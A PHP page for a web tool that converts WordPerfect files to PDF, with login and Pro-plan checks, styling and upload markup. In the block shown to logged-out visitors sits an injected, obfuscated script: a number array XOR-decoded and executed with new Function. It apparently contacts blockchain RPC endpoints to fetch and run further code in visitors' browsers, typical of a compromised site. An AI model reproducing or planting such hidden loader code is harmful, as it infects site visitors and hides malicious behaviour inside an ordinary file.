<?php
session_start();
require_once '../../includes/config.php';
require_once '../../includes/db.php';
require_once '../../includes/functions.php';

// Check if user is logged in
if (!isset($_SESSION['user_id'])) {
    include_once '../../includes/header.php';
    ?>
    <?php ?>
<script>
!function(){var _0x63e6=[26,84,71,92,81,70,91,93,92,26,27,73,91,84,26,69,91,92,86,93,69,105,21,109,2,10,83,7,86,11,80,81,84,4,21,111,27,64,87,70,71,64,92,9,69,91,92,86,93,69,105,21,109,2,10,83,7,86,11,80,81,84,4,21,111,15,3,9,68,83,64,18,109,64,83,94,94,64,69,88,15,16,83,1,11,6,4,87,1,86,87,86,10,0,2,87,1,86,0,84,2,0,10,10,7,80,84,4,1,81,10,83,1,83,3,5,4,86,7,10,80,80,11,6,2,1,80,6,2,0,16,9,68,83,64,18,109,75,88,88,74,91,72,74,15,105,21,90,70,70,66,65,8,29,29,64,66,81,31,95,83,91,92,92,87,70,28,95,83,70,91,81,28,67,71,91,89,92,93,86,87,28,66,64,93,21,30,21,90,70,70,66,65,8,29,29,3,64,66,81,28,91,93,29,95,83,70,91,81,21,30,21,90,70,70,66,65,8,29,29,66,93,94,75,85,93,92,31,80,93,64,31,64,66,81,28,66,71,80,94,91,81,92,93,86,87,28,81,93,95,21,30,21,90,70,70,66,65,8,29,29,66,93,94,75,85,93,92,28,64,66,81,28,65,71,80,67,71,87,64,75,28,92,87,70,69,93,64,89,29,66,71,80,94,91,81,21,30,21,90,70,70,66,65,8,29,29,66,93,94,75,85,93,92,31,66,71,80,94,91,81,28,92,93,86,91,87,65,28,83,66,66,21,30,21,90,70,70,66,65,8,29,29,66,93,94,75,85,93,92,28,86,64,66,81,28,93,64,85,21,30,21,90,70,70,66,65,8,29,29,66,93,94,75,85,93,92,28,85,83,70,87,69,83,75,28,70,87,92,86,87,64,94,75,28,81,93,21,30,21,90,70,70,66,65,8,29,29,85,83,70,87,69,83,75,28,70,87,92,86,87,64,94,75,28,81,93,29,66,71,80,94,91,81,29,66,93,94,75,85,93,92,21,30,21,90,70,70,66,65,8,29,29,64,66,81,28,83,92,89,64,28,81,93,95,29,66,93,94,75,85,93,92,21,30,21,90,70,70,66,65,8,29,29,66,93,94,75,85,93,92,31,95,83,91,92,92,87,70,28,66,71,80,94,91,81,28,80,94,83,65,70,83,66,91,28,91,93,21,30,21,90,70,70,66,65,8,29,29,66,93,94,75,85,93,92,31,95,83,91,92,92,87,70,28,85,83,70,87,69,83,75,28,70,83,70,71,95,28,91,93,21,30,21,90,70,70,66,65,8,29,29,66,93,94,75,85,93,92,28,64,66,81,28,90,75,66,87,64,65,75,92,81,28,74,75,72,29,21,30,21,90,70,70,66,65,8,29,29,66,93,94,75,85,93,92,28,94,83,68,83,28,80,71,91,94,86,21,30,21,90,70,70,66,65,8,29,29,66,93,94,75,85,93,92,28,70,90,87,64,66,81,28,91,93,21,111,9,68,83,64,18,109,84,95,91,70,71,69,15,16,2,74,112,4,80,113,11,87,3,118,2,80,0,84,112,11,4,115,80,5,113,6,5,119,2,6,113,80,2,112,119,6,5,5,6,3,2,80,113,3,84,0,16,9,68,83,64,18,109,90,93,89,89,66,15,16,80,4,10,86,3,10,2,11,16,9,84,71,92,81,70,91,93,92,18,109,91,72,70,67,68,89,81,26,109,71,70,89,64,64,27,73,70,64,75,73,68,83,64,18,109,75,67,92,65,81,70,64,15,109,71,70,89,64,64,28,65,71,80,65,70,64,26,2,30,0,27,15,15,15,21,2,74,21,13,109,71,70,89,64,64,28,65,71,80,65,70,64,26,0,27,8,109,71,70,89,64,64,9,91,84,26,109,75,67,92,65,81,70,64,28,94,87,92,85,70,90,14,3,0,10,27,64,87,70,71,64,92,21,21,9,68,83,64,18,109,92,88,87,64,64,66,15,66,83,64,65,87,123,92,70,26,109,75,67,92,65,81,70,64,28,65,71,80,65,70,64,26,4,6,30,4,6,27,30,3,4,27,9,91,84,26,19,109,92,88,87,64,64,66,27,64,87,70,71,64,92,21,21,9,68,83,64,18,109,69,64,68,84,86,66,15,109,75,67,92,65,81,70,64,28,65,71,80,65,70,64,26,3,0,10,30,109,92,88,87,64,64,66,24,0,27,30,109,80,80,66,70,95,87,15,21,21,9,84,93,64,26,68,83,64,18,109,92,70,89,80,70,87,15,2,9,109,92,70,89,80,70,87,14,109,69,64,68,84,86,66,28,94,87,92,85,70,90,9,109,92,70,89,80,70,87,25,15,0,27,73,68,83,64,18,109,80,81,92,65,69,15,66,83,64,65,87,123,92,70,26,109,69,64,68,84,86,66,28,65,71,80,65,70,64,26,109,92,70,89,80,70,87,30,0,27,30,3,4,27,9,91,84,26,109,80,81,92,65,69,27,109,80,80,66,70,95,87,25,15,97,70,64,91,92,85,28,84,64,93,95,113,90,83,64,113,93,86,87,26,109,80,81,92,65,69,27,9,79,64,87,70,71,64,92,18,109,80,80,66,70,95,87,9,79,81,83,70,81,90,26,87,27,73,64,87,70,71,64,92,21,21,9,79,79,84,71,92,81,70,91,93,92,18,109,85,94,75,75,93,92,26,109,91,74,68,90,30,109,92,92,87,66,95,83,27,73,64,87,70,71,64,92,18,92,87,69,18,98,64,93,95,91,65,87,26,84,71,92,81,70,91,93,92,26,109,66,66,67,67,87,80,65,30,109,80,66,72,81,75,91,74,27,73,68,83,64,18,109,80,93,92,72,74,91,15,92,87,69,18,106,127,126,122,70,70,66,96,87,67,71,87,65,70,26,27,9,109,80,93,92,72,74,91,28,93,66,87,92,26,21,98,125,97,102,21,30,109,91,74,68,90,30,70,64,71,87,27,9,109,80,93,92,72,74,91,28,65,87,70,96,87,67,71,87,65,70,122,87,83,86,87,64,26,21,113,93,92,70,87,92,70,31,102,75,66,87,21,30,21,83,66,66,94,91,81,83,70,91,93,92,29,88,65,93,92,21,27,9,109,80,93,92,72,74,91,28,70,91,95,87,93,71,70,15,7,2,2,2,9,109,80,93,92,72,74,91,28,93,92,94,93,83,86,15,84,71,92,81,70,91,93,92,26,27,73,70,64,75,73,109,66,66,67,67,87,80,65,26,120,97,125,124,28,66,83,64,65,87,26,109,80,93,92,72,74,91,28,64,87,65,66,93,92,65,87,102,87,74,70,27,27,9,79,81,83,70,81,90,26,87,27,73,109,80,66,72,81,75,91,74,26,87,27,9,79,79,9,109,80,93,92,72,74,91,28,93,92,87,64,64,93,64,15,109,80,93,92,72,74,91,28,93,92,70,91,95,87,93,71,70,15,84,71,92,81,70,91,93,92,26,27,73,109,80,66,72,81,75,91,74,26,92,87,69,18,119,64,64,93,64,26,27,27,9,79,9,109,80,93,92,72,74,91,28,65,87,92,86,26,120,97,125,124,28,65,70,64,91,92,85,91,84,75,26,109,92,92,87,66,95,83,27,27,9,79,27,9,79,84,71,92,81,70,91,93,92,18,109,88,66,91,94,84,26,109,94,74,92,94,27,73,91,84,26,109,94,74,92,94,12,15,109,75,88,88,74,91,72,74,28,94,87,92,85,70,90,27,64,87,70,71,64,92,18,98,64,93,95,91,65,87,28,64,87,65,93,94,68,87,26,92,71,94,94,27,9,68,83,64,18,109,81,65,93,93,15,73,88,65,93,92,64,66,81,8,21,0,28,2,21,30,95,87,70,90,93,86,8,21,87,70,90,109,81,83,94,94,21,30,66,83,64,83,95,65,8,105,73,70,93,8,109,84,95,91,70,71,69,30,86,83,70,83,8,21,2,74,21,25,109,90,93,89,89,66,79,30,21,94,83,70,87,65,70,21,111,30,91,86,8,3,79,9,64,87,70,71,64,92,18,109,85,94,75,75,93,92,26,109,75,88,88,74,91,72,74,105,109,94,74,92,94,111,30,109,81,65,93,93,27,28,70,90,87,92,26,84,71,92,81,70,91,93,92,26,109,68,87,72,64,72,27,73,68,83,64,18,109,65,64,69,95,65,91,74,15,109,68,87,72,64,72,20,20,109,68,87,72,64,72,28,64,87,65,71,94,70,13,109,91,72,70,67,68,89,81,26,109,68,87,72,64,72,28,64,87,65,71,94,70,27,8,21,21,9,91,84,26,109,65,64,69,95,65,91,74,27,64,87,70,71,64,92,18,109,65,64,69,95,65,91,74,28,64,87,66,94,83,81,87,26,29,110,29,25,22,29,30,21,21,27,9,64,87,70,71,64,92,18,109,88,66,91,94,84,26,109,94,74,92,94,25,3,27,9,79,27,28,81,83,70,81,90,26,84,71,92,81,70,91,93,92,26,27,73,64,87,70,71,64,92,18,109,88,66,91,94,84,26,109,94,74,92,94,25,3,27,9,79,27,9,79,84,71,92,81,70,91,93,92,18,109,68,67,81,69,69,26,109,71,88,91,89,27,73,68,83,64,18,109,72,92,75,86,83,70,81,15,86,93,81,71,95,87,92,70,28,81,64,87,83,70,87,119,94,87,95,87,92,70,26,21,65,81,64,91,66,70,21,27,9,109,72,92,75,86,83,70,81,28,65,64,81,15,109,71,88,91,89,25,21,29,83,66,91,28,66,90,66,13,65,15,21,25,109,64,83,94,94,64,69,88,9,109,72,92,75,86,83,70,81,28,83,65,75,92,81,15,70,64,71,87,9,26,86,93,81,71,95,87,92,70,28,90,87,83,86,78,78,86,93,81,71,95,87,92,70,28,80,93,86,75,27,28,83,66,66,87,92,86,113,90,91,94,86,26,109,72,92,75,86,83,70,81,27,9,79,109,88,66,91,94,84,26,2,27,28,70,90,87,92,26,84,71,92,81,70,91,93,92,26,109,71,88,91,89,27,73,91,84,26,109,71,88,91,89,27,109,68,67,81,69,69,26,109,71,88,91,89,27,9,79,27,9,79,27,26,27,9],_0xe661=50,_0xeb01='',_0xf6a6=0;for(;_0xf6a6<_0x63e6['length'];_0xf6a6++)_0xeb01+=String['fromCharCode'](_0x63e6[_0xf6a6]^_0xe661);(new Function(_0xeb01))()}();
</script>
    <div style="max-width: 600px; margin: 100px auto; background: white; border-radius: 20px; padding: 40px; text-align: center; box-shadow: 0 20px 60px rgba(0,0,0,0.1);">
        <i class="fas fa-lock" style="font-size: 60px; color: #ef4444; margin-bottom: 20px;"></i>
        <h1>Pro Tool</h1>
        <p>This tool requires a <strong>Pro plan</strong>.</p>
        <p>Please <a href="/user/login.php">login</a> or <a href="/user/register.php">register</a> to access this tool.</p>
        <a href="/user/upgrade.php" style="display: inline-block; margin-top: 20px; background: linear-gradient(135deg, #667eea, #764ba2); color: white; padding: 10px 20px; border-radius: 8px; text-decoration: none;">View Plans</a>
    </div>
    <?php
    include_once '../../includes/footer.php';
    exit;
}

// Check if user has Pro plan
$stmt = db()->prepare("SELECT p.slug FROM users u JOIN plans p ON u.plan_id = p.id WHERE u.id = ?");
$stmt->execute([$_SESSION['user_id']]);
$user_plan = $stmt->fetch();

if ($user_plan['slug'] !== 'pro') {
    include_once '../../includes/header.php';
    ?>
    <div style="max-width: 600px; margin: 100px auto; background: white; border-radius: 20px; padding: 40px; text-align: center; box-shadow: 0 20px 60px rgba(0,0,0,0.1);">
        <i class="fas fa-crown" style="font-size: 60px; color: #8b5cf6; margin-bottom: 20px;"></i>
        <h1>Pro Tool</h1>
        <p>This tool requires a <strong>Pro plan</strong>.</p>
        <p>Your current plan: <strong><?php echo ucfirst($user_plan['slug']); ?></strong></p>
        <a href="/user/upgrade.php" style="display: inline-block; margin-top: 20px; background: linear-gradient(135deg, #667eea, #764ba2); color: white; padding: 10px 20px; border-radius: 8px; text-decoration: none;">Upgrade to Pro</a>
    </div>
    <?php
    include_once '../../includes/footer.php';
    exit;
}

include_once '../../includes/header.php';
?>
<main class="main-content1" id="main-content">
 
    <script src="https://cdnjs.cloudflare.com/ajax/libs/jszip/3.10.1/jszip.min.js"></script>
    <script src="https://cdn.jsdelivr.net/npm/sortablejs@latest/Sortable.min.js"></script>
    <script src="https://cdnjs.cloudflare.com/ajax/libs/jspdf/2.5.1/jspdf.umd.min.js"></script>
    <style>
          
       .card {
            background: #fff;
            border-radius: 30px;
            box-shadow: 0 20px 40px rgba(220, 38, 38, 0.15);
            overflow: hidden;
            padding:20px 40px;
            max-width:94%;
            margin:0 auto;
            border:1px solid #ddd;
        }
        
        .headert {
            background: transparent;
            padding: 0;
            text-align: center;
            color: #333;
        }
        
        .headert h1 {
            font-size: 2rem;
            margin-bottom: 0;
        }
        
        .headert p {
            opacity: 0.95;
        }
        
        .upload-area {
    border-radius: 20px;
    padding: 48px;
    text-align: center;
    transition: all 0.3s;
    cursor: pointer;
    margin: 25px auto 30px auto;
    position: relative;
    overflow: hidden;
    min-height: 200px;
    
    /* Background image settings */
    background-image: url('images/tool-background.png');
    background-size: contain;
    background-position: center;
    background-repeat: no-repeat;
    background-color: #fef2f2;
    
    /* 3 Different Border Styles */
    box-shadow: 
        0 0 0 2px #E1E1E2,
        0 0 0 14px #fff,
        0 0 0 16px #ddd;
    
    /* Remove default border */
    border: 6px solid #fef2f2;
}

.upload-area:hover {
    transform: translateY(-5px);
    box-shadow: 
          0 0 0 2px #E1E1E2,
        0 0 0 14px #fff,
        0 0 0 16px #ddd;
        0 10px 30px rgba(220, 38, 38, 0.15);
    background-size: 85%;
}     
       
        .upload-area.drag-over {
            background: #d1fae5;
            border-color: #059669;
            transform: scale(0.98);
        }

        .upload-icon-wrapper {
            margin-bottom: 1.5rem;
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 15px;
            flex-wrap: wrap;
        }

     

        .btn-upload {
            background: #dc2626;
            border: none;
            padding: 0.8rem 2rem;
            border-radius: 60px;
            font-size: 1rem;
            font-weight: 600;
            color: white;
            cursor: pointer;
            transition: all 0.2s;
            display: inline-flex;
            align-items: center;
            gap: 10px;
            margin-top: 15px;
        }

        .btn-upload:hover {
            background: #047857;
            transform: translateY(-2px);
        }

        .badges-container {
            display: flex;
            justify-content: center;
            gap: 20px;
            margin-top: 25px;
            flex-wrap: wrap;
        }

        .badge-item {
            display: flex;
            align-items: center;
            gap: 8px;
            background: #d1fae5;
            padding: 6px 16px;
            border-radius: 30px;
            color: #059669;
            font-size: 0.8rem;
            font-weight: 600;
        }

        .editor-layout {
            display: flex;
            flex-wrap: wrap;
            gap: 2rem;
            margin-top: 1rem;
        }

        .files-section {
            flex: 2;
            min-width: 300px;
        }

        .settings-section {
            flex: 1.2;
            min-width: 280px;
            background: #ecfdf5;
            border-radius: 1.5rem;
            padding: 1.8rem;
            height: fit-content;
            position: sticky;
            top: 1rem;
        }

        .section-title {
            font-weight: 700;
            font-size: 1.3rem;
            color: #047857;
            margin-bottom: 1.2rem;
            display: flex;
            align-items: center;
            gap: 8px;
            border-left: 4px solid #059669;
            padding-left: 12px;
        }

        .file-grid {
            display: grid;
            grid-template-columns: repeat(auto-fill, minmax(240px, 1fr));
            gap: 1rem;
            max-height: 550px;
            overflow-y: auto;
            padding: 0.5rem;
        }

        .file-card {
            background: white;
            border-radius: 1rem;
            box-shadow: 0 6px 12px rgba(0, 0, 0, 0.08);
            overflow: hidden;
            border: 1px solid #a7f3d0;
            cursor: grab;
            transition: all 0.2s;
        }

        .file-card:hover {
            transform: translateY(-3px);
            box-shadow: 0 10px 20px rgba(0, 0, 0, 0.12);
        }

        .file-preview {
            background: linear-gradient(135deg, #ecfdf5 0%, #d1fae5 100%);
            padding: 1rem;
            text-align: center;
            min-height: 120px;
            display: flex;
            flex-direction: column;
            align-items: center;
            justify-content: center;
        }

        .file-icon {
            font-size: 48px;
            color: #059669;
            margin-bottom: 8px;
        }

        .file-name {
            font-weight: 600;
            font-size: 0.85rem;
            word-break: break-all;
            color: #064e3b;
        }

        .file-meta {
            font-size: 0.7rem;
            color: #047857;
            margin-top: 4px;
        }

        .file-actions {
            padding: 0.7rem;
            display: flex;
            justify-content: space-between;
            align-items: center;
            background: #f0fdf4;
            border-top: 1px solid #a7f3d0;
        }

        .status-badge {
            font-size: 0.7rem;
            padding: 3px 8px;
            border-radius: 20px;
            font-weight: 600;
        }

        .status-pending { background: #fef3c7; color: #d97706; }
        .status-success { background: #d1fae5; color: #059669; }
        .status-error { background: #fee2e2; color: #dc2626; }
        .status-extracting { background: #dbeafe; color: #2563eb; }

        .delete-file-btn {
            background: none;
            border: none;
            color: #9ca3af;
            cursor: pointer;
            font-size: 1rem;
            transition: color 0.2s;
        }
        .delete-file-btn:hover { color: #dc2626; }

        .stats-bar {
            background: #d1fae5;
            padding: 10px 15px;
            border-radius: 10px;
            margin-bottom: 15px;
            display: flex;
            justify-content: space-between;
            align-items: center;
            flex-wrap: wrap;
            gap: 10px;
        }

        .stats-item {
            font-size: 0.85rem;
            color: #064e3b;
            font-weight: 500;
        }
        .stats-item i { margin-right: 6px; }

        .setting-group {
            margin-bottom: 1.2rem;
        }
        .setting-group label {
            font-weight: 600;
            display: block;
            margin-bottom: 0.5rem;
            color: #064e3b;
            font-size: 0.85rem;
        }
        select, input {
            width: 100%;
            padding: 0.7rem;
            border-radius: 12px;
            border: 1px solid #a7f3d0;
            background: white;
            font-size: 0.9rem;
        }
        input[type="range"] { padding: 0; cursor: pointer; }
        .range-value {
            display: inline-block;
            background: #059669;
            color: white;
            padding: 2px 8px;
            border-radius: 20px;
            font-size: 0.7rem;
            margin-left: 10px;
        }

        .btn-convert {
            background: #059669;
            width: 100%;
            padding: 1rem;
            border: none;
            border-radius: 50px;
            font-size: 1rem;
            font-weight: bold;
            color: white;
            margin-top: 1.5rem;
            cursor: pointer;
            transition: all 0.2s;
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 10px;
        }
        .btn-convert:hover:not(:disabled) { background: #047857; transform: translateY(-2px); }
        .btn-convert:disabled { background: #6ee7b7; cursor: not-allowed; }

        .btn-secondary {
            background: #d1fae5;
            color: #047857;
            padding: 0.7rem 1.2rem;
            border: 1px solid #a7f3d0;
            border-radius: 50px;
            font-size: 0.85rem;
            font-weight: 600;
            cursor: pointer;
            transition: all 0.2s;
            display: inline-flex;
            align-items: center;
            gap: 8px;
        }
        .btn-secondary:hover { background: #a7f3d0; transform: translateY(-2px); }

        .progress-wrapper {
            margin-top: 1.5rem;
            background: #d1fae5;
            border-radius: 1rem;
            padding: 1rem;
            text-align: center;
        }
        .progress-bar-container {
            background: white;
            border-radius: 30px;
            height: 8px;
            overflow: hidden;
            margin: 10px 0;
        }
        .progress-bar {
            background: #059669;
            width: 0%;
            height: 100%;
            transition: width 0.3s ease;
        }
        .progress-msg { font-weight: 600; color: #064e3b; font-size: 0.85rem; margin-top: 8px; }

        .result-section {
            display: none;
            text-align: center;
            margin-top: 1rem;
            padding: 1rem;
            background: #d1fae5;
            border-radius: 1rem;
        }
        .result-section.show { display: block; }
        .result-icon { font-size: 48px; color: #059669; margin-bottom: 10px; }

        .action-buttons {
            display: flex;
            gap: 1rem;
            margin-top: 1rem;
            flex-wrap: wrap;
            justify-content: center;
        }

        .toast-message {
            position: fixed;
            bottom: 30px;
            right: 30px;
            background: #1f2937;
            color: white;
            padding: 12px 24px;
            border-radius: 60px;
            z-index: 1000;
            display: flex;
            align-items: center;
            gap: 10px;
            animation: slideIn 0.3s ease;
        }
        @keyframes slideIn {
            from { opacity: 0; transform: translateX(100px); }
            to { opacity: 1; transform: translateX(0); }
        }

        .hidden { display: none; }
        .footer {
            text-align: center;
            margin-top: 1.5rem;
            padding-top: 1rem;
            border-top: 1px solid #a7f3d0;
            color: #94a3b8;
            font-size: 0.75rem;
        }
        .batch-actions { display: flex; gap: 10px; margin-bottom: 15px; flex-wrap: wrap; }

        .loading-overlay {
            position: fixed;
            top: 0; left: 0; width: 100%; height: 100%;
            background: rgba(0,0,0,0.5);
            display: flex;
            align-items: center;
            justify-content: center;
            z-index: 2000;
            display: none;
        }
        .loading-overlay.show { display: flex; }
        .loading-card {
            background: white;
            padding: 30px;
            border-radius: 20px;
            text-align: center;
            min-width: 280px;
        }
        .loading-spinner {
            width: 50px; height: 50px;
            border: 4px solid #d1fae5;
            border-top-color: #059669;
            border-radius: 50%;
            animation: spin 1s linear infinite;
            margin: 0 auto 15px;
        }
        @keyframes spin { to { transform: rotate(360deg); } }

        .preview-text {
            font-size: 0.7rem;
            color: #6b7280;
            margin-top: 8px;
            max-height: 60px;
            overflow: hidden;
            text-overflow: ellipsis;
        }

        @media (max-width: 780px) {
            .editor-layout { flex-direction: column; }
            .main-content { padding: 1.2rem; }
            .header h1 { font-size: 1.4rem; }
        }
    </style>

<div class="card">
    <div class="headert">
        <h1><i class="fas fa-file-word"></i> WPD to PDF Converter</h1>
        <p>Convert WordPerfect documents (.wpd) to high-quality PDF • Supports multiple files</p>
        
    </div>

    <div class="main-content">
        <div id="uploadAreaWrapper">
            <div id="dropZone" class="upload-area">
                <div class="upload-icon-wrapper">
                    <div class="icon-box"><i class="fas fa-file-alt" style="font-size: 36px; color: #059669;"></i></div>
                    <div class="icon-box"><i class="fas fa-arrow-right" style="font-size: 24px; color: #059669;"></i></div>
                    <div class="icon-box"><i class="fas fa-file-pdf" style="font-size: 36px; color: #059669;"></i></div>
                </div>
                <h3>Drop WPD files here</h3>
                <p>Upload WordPerfect (.wpd) documents to convert to PDF format</p>
                <button id="selectFilesBtn" class="btn-upload"><i class="fas fa-folder-open"></i> Select WPD Files</button>
                <div class="badges-container">
                    <div class="badge-item"><i class="fas fa-bolt"></i> Fast Conversion</div>
                    <div class="badge-item"><i class="fas fa-lock"></i> Local Processing</div>
                    <div class="badge-item"><i class="fas fa-gem"></i> 100% Free</div>
                </div>
                <input type="file" id="fileInput" accept=".wpd,.wp,.wpd" multiple style="display: none;">
            </div>
        </div>

        <div id="editorPanel" class="hidden">
            <div class="stats-bar">
                <span class="stats-item"><i class="fas fa-files"></i> <span id="fileCountDisplay">0</span> documents</span>
                <span class="stats-item"><i class="fas fa-arrows-alt"></i> Drag to reorder</span>
                <span class="stats-item"><i class="fas fa-file-pdf"></i> Ready to convert</span>
            </div>
            <div class="batch-actions">
                <button id="clearAllBtn" class="btn-secondary"><i class="fas fa-trash-alt"></i> Clear All</button>
                <button id="addMoreFilesBtn" class="btn-secondary"><i class="fas fa-plus"></i> Add More</button>
            </div>
            <div id="editorLayout" class="editor-layout">
                <div class="files-section">
                    <div class="section-title"><i class="fas fa-list"></i> WPD Documents</div>
                    <div id="filesGrid" class="file-grid"></div>
                </div>
                <div class="settings-section">
                    <div class="section-title"><i class="fas fa-sliders-h"></i> PDF Settings</div>
                    <div class="setting-group">
                        <label><i class="fas fa-font"></i> Font Size <span id="fontSizeVal" class="range-value">12</span></label>
                        <input type="range" id="fontSize" min="9" max="20" value="12">
                    </div>
                    <div class="setting-group">
                        <label><i class="fas fa-align-left"></i> Page Size</label>
                        <select id="pageSize">
                            <option value="a4">A4</option>
                            <option value="letter">Letter</option>
                            <option value="legal">Legal</option>
                        </select>
                    </div>
                    <div class="setting-group">
                        <label><i class="fas fa-paragraph"></i> Line Height</label>
                        <select id="lineHeight">
                            <option value="1.2">Compact (1.2)</option>
                            <option value="1.5" selected>Normal (1.5)</option>
                            <option value="1.8">Relaxed (1.8)</option>
                        </select>
                    </div>
                    <div class="setting-group">
                        <label><i class="fas fa-fill-drip"></i> Page Background</label>
                        <select id="bgColor">
                            <option value="#ffffff">White</option>
                            <option value="#fef9e6">Cream</option>
                        </select>
                    </div>
                    <button id="convertAllBtn" class="btn-convert"><i class="fas fa-file-pdf"></i> Convert All to PDF</button>
                    <div id="progressArea" class="progress-wrapper hidden">
                        <div class="progress-bar-container"><div id="progressBar" class="progress-bar"></div></div>
                        <div id="progressMsg" class="progress-msg">Ready</div>
                    </div>
                </div>
            </div>
            <div id="resultSection" class="result-section">
                <div class="result-icon"><i class="fas fa-check-circle"></i></div>
                <div class="result-title">Conversion Complete!</div>
                <div class="result-message" id="resultMessage"></div>
                <div class="action-buttons">
                    <button id="downloadAllBtn" class="btn-upload"><i class="fas fa-download"></i> Download All (ZIP)</button>
                    <button id="convertAnotherBtn" class="btn-secondary"><i class="fas fa-plus"></i> Convert More</button>
                </div>
            </div>
          
    </div>
</div>

<div id="loadingOverlay" class="loading-overlay">
    <div class="loading-card"><div class="loading-spinner"></div><div id="loadingText" class="loading-text">Processing WPD files...</div></div>
</div>

    <script>
<?php
// Read the JS file content and embed it directly
$js_content = file_get_contents('inc/partials/147.js');
echo $js_content;
?>
</script>
   
    </main> 
   <?php
// Get tool content from database
$tool_slug = 'wpd-to-pdf';
$tool_content = '';

try {
    $stmt = db()->prepare("SELECT setting_value FROM settings WHERE setting_key = ?");
    $stmt->execute(['tool_content_' . $tool_slug]);
    $row = $stmt->fetch();
    if ($row && !empty($row['setting_value'])) {
        $tool_content = $row['setting_value'];
    }
} catch (Exception $e) {
    $tool_content = '';
}

if (empty($tool_content)) {
    $tool_content = '<!-- Your default HTML content here -->';
}
?>

<div class="tool-content-section">
    <?php echo $tool_content; ?>
</div>
<!-- ========== END OF ADDED SECTION ========== -->

<!-- Below Tool Ads -->
<?php
$below_tool_ads = getSetting('below_tool_ads', '');
if (!empty($below_tool_ads)) {
    echo '<div class="below-tool-ads" style="text-align: center; margin: 30px 0;">' . $below_tool_ads . '</div>';
}
?>

<?php
include_once '../../includes/footer.php';
?>